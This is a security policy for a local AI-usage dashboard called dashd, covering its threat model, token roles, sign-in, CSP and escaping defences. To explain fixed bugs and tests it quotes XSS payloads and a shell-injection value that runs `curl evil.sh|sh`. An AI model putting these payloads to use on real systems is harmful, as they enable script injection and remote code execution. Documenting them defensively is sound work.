# Security

## Threat model

`dashd` is a local single-user tool. It reads log files written by other programs,
keeps them in a SQLite database on the same machine, and serves HTML from that
database over HTTP.

The defaults are chosen for that case and are safe for it:

* The listener binds **`127.0.0.1`**. Nothing off-host can reach it.
* There is **no authentication** by default, because there is nothing to
  authenticate to on a loopback-only socket.

What the default does not cover:

* **`-addr 0.0.0.0` exposes real data.** Project paths, session titles, model
  names and dollar figures come straight from agent logs. Anyone who can reach
  the port can read all of it, and it says things about your work and your
  machine. There is no built-in authorization model beyond a single shared
  token, so treat `-addr 0.0.0.0` without `-auth-token` as a disclosure. The
  container image is loopback-only for the same reason; publishing it takes an
  explicit `-addr` and a token, and the Dockerfile says so.
* **Log contents are untrusted input.** Model ids, paths and session titles are
  attacker-controlled from the browser's point of view — anyone who can get a
  crafted string into an agent log controls what the dashboard renders. That is
  a wider set of people than it first sounds: anything that can write into a
  scanned log directory, which includes a malicious package in a project you
  cloned, an agent following an instruction it found in a transcript, and
  anyone with write access to your home directory. See below for what is
  actually enforced on each side.
* **The database file is as sensitive as the logs.** It holds the same project
  paths and costs in queryable form, unencrypted. It is gitignored; keep it that
  way.

### Authentication and roles

A network-exposed instance needs a token, and dashd enforces that: a
non-loopback `-addr` without `-auth-token` (or `-read-token`) is refused at
startup unless `-insecure-no-auth` is passed. There are four roles, each with
its own token:

| Token | Grants | Give it to |
|---|---|---|
| `-ingest-token` | `POST /api/ingest`, `GET /api/models` only | push agents (laptops) |
| `-read-token` | read-only access to the dashboard, read APIs (`/api/summary`, `/api/insights`, `/api/digest`, `/api/stats`, `/api/limits`, `/api/line`, `/api/notes`, `/api/team`, `/api/leaderboard`, `/api/commits`, `/api/compare`, `/api/heatmap`, `/api/plan-advice`, `/api/events`, `/api/analytics`, `/api/sessions`, `/api/export`, `/api/schema`, `/api/query`, `/api/models`) and `/mcp`; cannot ingest or run admin actions | LLMs, MCP clients, scripts, the tray app, external services |
| `-auth-token` | the dashboard and its read APIs, plus ingest; also admin when no admin token is set | people, Grafana |
| `-admin-token` | reprice, prune, forget a session, rename a machine, edit chart notes | whoever maintains the server |

`-machine-tokens-file` holds `machine token` lines: each such ingest token may
only push as its own machine, whatever the request body says, so a stolen
laptop cannot overwrite another machine's sessions.

`dashd token create` issues tokens kept in the database instead (roles
`ingest`, `read`, `admin`). Only a SHA-256 hash of each is stored, the
plaintext is printed once, and `dashd token revoke` takes effect within
seconds. An ingest token issued to a developer fixes the developer of every
row it pushes; a session uid pushed by a different developer or machine is
namespaced rather than written over. Browser sign-in with an issued token sets
a cookie bound to that token's id and hash, so revoking it signs the browser
out. Each developer's usage is private to them and admins until they opt in;
while anyone is private, raw SQL (`/api/query`, `/api/schema` and the MCP
equivalents) needs an admin token, because SQL can read every row.

Single sign-on (`-oidc-issuer`) uses the OpenID Connect authorization code
flow with PKCE, a one-time state tied to the browser by a cookie, and a nonce.
The ID token's signature is checked against the provider's published keys.
`none` and HMAC algorithms are refused, as are tokens with the wrong issuer,
audience or nonce, expired tokens and unverified email addresses. A signed-in
browser holds a random session secret. Only its SHA-256 is stored, so an admin
signing a user out, disabling them or removing them takes effect on the next
request. A user is pinned to the provider account (`sub`) that first signed in
with their email. The client secret is read from a file or the environment,
never a flag. The admin view refuses changes that would leave no way to sign
in as an admin.

API clients send `Authorization: Bearer <token>`. Browsers are sent to `/login`,
which sets a cookie: `HttpOnly`, `SameSite=Strict`, `Secure` over TLS, and an
HMAC of the token rather than the token itself, so rotating the token signs
everyone out. A state-changing request authenticated by cookie must also
carry `X-Dashd-Request`, which a cross-site form cannot send. Failed logins
are rate limited per address and logged at most once a minute per address.

With no token at all, admin endpoints answer only requests from loopback.

### Keeping tokens out of argv

A flag value is in the process's `argv`, which on Linux is readable by every
local user through `ps`. So:

* Prefer `-auth-token-file`, `-read-token-file`, `-ingest-token-file` and
  `-admin-token-file`: a file holding only the token, mode 0600 (dashd warns
  if it is readable by others). The installers write the token this way.
* `DASHD_AUTH_TOKEN`, `DASHD_READ_TOKEN`, `DASHD_INGEST_TOKEN` and
  `DASHD_ADMIN_TOKEN` also work, and are what `docker-compose.yml` uses.
* The order is: flag, then file, then environment.

The token is transport-level only. Put TLS in front (Caddy, Tailscale, or
dashd's own `-tls-cert`/`-tls-key`) before exposing it beyond a trusted
network; `dashd push` warns when the remote is plain HTTP.

### Browser attacks on a local dashboard

Loopback with no token is safe from the network, but every page the user
opens runs in a browser on the same machine. Two defences cover that:

* **Cross-site writes.** Any POST whose `Origin` or `Sec-Fetch-Site` says it
  came from another site is refused, and `/api/ingest` requires
  `application/json`, which a cross-site "simple" request cannot send. Ingest
  is also off by default for `serve-and-scan` (`-accept-ingest` turns it on).
* **DNS rebinding.** With no token, the `Host` header must be an IP literal,
  `localhost`, `*.localhost`, or a name listed in `-allowed-hosts`.

### Pushed data

The server prices every pushed call itself and derives its calendar day from
the timestamp, ignoring the client's figures. A session id pushed by a second
machine is stored as `<machine>::<id>` rather than replacing the first
machine's session. Machine names are limited to letters, digits, space,
`.`, `_` and `-`, at most 64 characters. Push agents can strip paths before
they leave the machine with `-redact-paths home|basename|hash` and
`-redact-titles`.

### The proxy's budget endpoints

`dashd proxy` answers `/_dashd/budgets` (spend and state) and `/_dashd/budgets/override` (lift a budget for up to 7 days) itself; those paths are never forwarded upstream. Both need `-admin-token` as a bearer token, compared in constant time, and are refused outright when no admin token is set. Each override is logged as an event with the caller's address and reason. Budgets also apply to requests marked `X-Dashd-Skip` or sent by a skipped harness, so a client cannot opt out of a block with a header.

### Releases

Release archives are listed in `checksums.txt`, which is signed with cosign
(keyless, GitHub OIDC). `install.sh`, `install.ps1` and `dashd self-update`
refuse an archive whose SHA-256 does not match, and `self-update` never
installs an older version than the running one. To check `checksums.txt`
itself:

    cosign verify-blob --bundle checksums.txt.sigstore.json \
      --certificate-identity-regexp 'https://github.com/tonym128/dashd/' \
      --certificate-oidc-issuer https://token.actions.githubusercontent.com \
      checksums.txt

**`-auth-token` is not a mitigation for script running in the page.** It is a
request header, checked before the response is built. A payload that executes
same-origin runs with the reader's authority, not with the token's: it can read
every project path and cost figure the page can see, and it can fetch every
endpoint the token would have unlocked. The token decides who may ask; it does
nothing about what the page does with what it is told. Same-origin script is
therefore treated as a full compromise of everything this document lists as
sensitive, and the controls below are about preventing it rather than about
limiting it.

### What is escaped, and how that is checked

The page is built in two halves and they are defended separately.

**Server-rendered markup** goes through `html/template`, which escapes
interpolated values by context, plus the `jsonList` helper for values placed
into a `<script>` block as JSON. `TestPageEscapesUntrustedValues` asserts this
with a payload of `</script><img src=x onerror=alert(1)>` in a project path and
a title: neither a live element nor a broken-out script block.

**Client-rendered markup** is assembled by string concatenation in the
modules `internal/web/assets/dashboard.js` sets up and is *not* covered by
that test — the Go template never sees most of it, because the values arrive as JSON and are
written into the DOM by the script. Every such value must go through the
script's `escapeHtml`, which escapes all six of `& < > " ' ` — both quotes and
the backtick. It is defined in `util.js` and used at every `title=` and `data-*` sink;
`app.js` reuses it. If you add a field, it needs the same treatment. CSV
exports prefix cells that start with `= + - @` with `'`, so a crafted project
path cannot become a spreadsheet formula.

Note what the tests on each side actually check, because they are not
interchangeable:

| Test | Layer it checks |
|---|---|
| `TestPageEscapesUntrustedValues` | the Go template, via a served page |
| `TestJSEscaperNeutralisesQuotesAndBacktick` | the escaper's own source — that it escapes both quotes and the backtick, and that the old `innerHTML` round-trip has not come back |
| `TestJSAttributeSinksEscapeTheirValues` | the `title=` and `data-resume-cmd=` sinks are wrapped in `escapeHtml`, read from the source |
| `TestJSProjectAndSessionNamesAreEscapedNotRaw` | the rendered `renderProjects` / `renderSessions` output, by running the script |
| `TestEveryResponseCarriesSecurityHeaders`, `TestCSPDoesNotAllowInlineScript`, `TestCSPNonceMatchesTheInlineScripts`, `TestCSPNonceChangesPerResponse` | the response headers, including that all three inline scripts carry the response's nonce |
| `TestJSHasNoInlineEventHandlers` | that no `on*=` attribute exists in the script, which is what makes the CSP's lack of `'unsafe-inline'` viable |
| `TestJSResumeCommandIsQuotedForSh` | `sh` quoting of the resume command, which is a different escaping problem entirely |

Only the first row exercises a browser-equivalent escaping; the two middle
script-source rows are static checks, which is a real limitation and is why the
row below them exists.

The client half was wrong once and the bug was instructive, so it is worth
stating what it was. `escapeHtml` used to round-trip its argument through a
detached element's `innerHTML`, which escapes `& < >` and neither quote. A
crafted project path of

    /tmp/evil" onmouseover="window.__xss1=1

therefore closed its own `title=` attribute and appended an event handler, and
the page rendered

    <td class="project-name" title="/tmp/evil" onmouseover="window.__xss1=1">

No new element could be injected, since `<` and `>` were escaped; the handler was
the whole attack, and this dashboard is built around hover tooltips, so
`onmouseover` fires on ordinary use. Reproduced in headless Chromium against a
crafted log. The replacement escapes by table lookup with no DOM involved, and
`TestJSEscaperNeutralisesQuotesAndBacktick`,
`TestJSAttributeSinksEscapeTheirValues` and
`TestJSProjectAndSessionNamesAreEscapedNotRaw` in `internal/web` assert it.

Two independent controls sit behind that, and either alone is worth having:

* A **Content-Security-Policy** with no `'unsafe-inline'` in `script-src`, so an
  event handler is refused however it reached the document. `style-src` does
  keep `'unsafe-inline'`, because the page writes `style` attributes throughout
  and a style attribute cannot execute script; that relaxation is deliberate and
  is the only one. The three inline `<script>` blocks — the payload, the filter
  state, and the script that prefills the filter form — carry a per-response
  nonce, which is why the inline `onclick` handlers were moved to `data-`
  attributes and one delegated listener.
* **No inline event handlers at all.** Inline handlers would have forced
  `'unsafe-inline'` into `script-src`, which would equally permit the injected
  handler the policy exists to stop. It also keeps values out of
  `onclick="f('${value}')"`, which nests a JS string inside an HTML attribute and
  is a quoting problem waiting for the first value containing a quote.

One command needs escaping that is not HTML escaping. The Copy button builds a
`sh` command line from the session's working directory and log path, and a value
of

    /x" ; curl evil.sh|sh ; "

closed the double-quoted argument and made the rest a second command. Each value
is now single-quoted for `sh`, where every character is inert, with the usual
`'\''` for the one character that can end that quoting.
`TestJSResumeCommandIsQuotedForSh` asserts it. This one is worth calling out
because the dashboard vouches for the string: it offers it on a button and
documents it as the way to resume a session.

`/healthz` is exempt from `-auth-token` so a container healthcheck does not need
the secret in its command, its compose file and every uptime monitor's config. It
returns call and session counts and nothing else — no paths, no models, no
titles — and its aggregate is cached for five seconds, so an unauthenticated
endpoint cannot be used to make the server scan its call table on demand.
`/favicon.svg` and `/favicon.ico` are exempt too, so the sign-in page can show
the icon. Without a sign-in they serve one
fixed image; with one, the icon is coloured by plan-limit usage. Exempt as well are the web app manifest
(`/manifest.webmanifest`) and the app icons it names, which browsers may fetch
without cookies: fixed files that never depend on usage. `/limits`, the page an
installed app opens on, needs the same sign-in as the dashboard.

### Outbound calls and other people's credentials

- **`-provider-usage`** reads Claude Code's OAuth token from
  `~/.claude/.credentials.json` (or the file under `CLAUDE_CONFIG_DIR`) for
  each request, or on macOS, when there is no such file, from the
  `Claude Code-credentials` Keychain item through `/usr/bin/security`, and
  sends it only to `api.anthropic.com`. The Keychain read is asked for once:
  macOS prompts for it, and a refused or unanswered prompt is not repeated
  until dashd restarts. `security`'s output is parsed in memory and its stderr
  is not kept. dashd never refreshes, stores, logs or pushes the token. Only
  the utilization percentage and reset time leave the machine. It is off unless
  asked for. For Antigravity the same flag runs `agy usage --json`, which uses
  agy's own sign-in. dashd passes it no input and keeps none of its stderr, and
  parses only the quota numbers from its output.
- **Webhook URLs** often carry a secret: a Slack or Discord path, or ntfy's
  `auth` parameter. Pass them as `DASHD_WEBHOOK_URL` in an env file rather than
  as `-webhook-url` in a command line or compose file, so they stay out of
  `ps` and out of version control. Alerts and digests contain spend, models
  and project names, so send them only to a channel you would show the
  dashboard to.
- **ntfy and email** secrets come only from `-ntfy-token-file`,
  `-smtp-password-file` or the environment; there is no flag that takes one.
  The SMTP password is sent only over verified TLS: a server that does not
  offer STARTTLS is refused, and `-smtp-tls none` with a password is an error.
  An ntfy token over plain `http://` is allowed for private networks but
  logged as a warning. Names from projects, budgets and accounts are cleaned
  before they reach a mail or HTTP header. Errors leave out webhook and topic
  URLs, tokens and passwords, so they do not reach the log. Anyone who knows
  an open ntfy topic's name can read it, so protect the topic.
- **`dashd-tray`** sends its read token only to the server it is configured
  for. Its config file stores the token file's path, never the token. Desktop
  notifications pass their text to `notify-send` and `osascript` as
  arguments, and to PowerShell through environment variables, never inside
  a script, so a window or account name from the server can't run as code.

## Reporting a vulnerability

Email **tmamacos@gmail.com** with a description and reproduction steps. Please
give a few days before public disclosure. Reports of parsing bugs that let a
crafted log inject content into a page, or that make the scanner lose or
duplicate history, are especially welcome.

I will not promise a fix timeline, but I will acknowledge the report.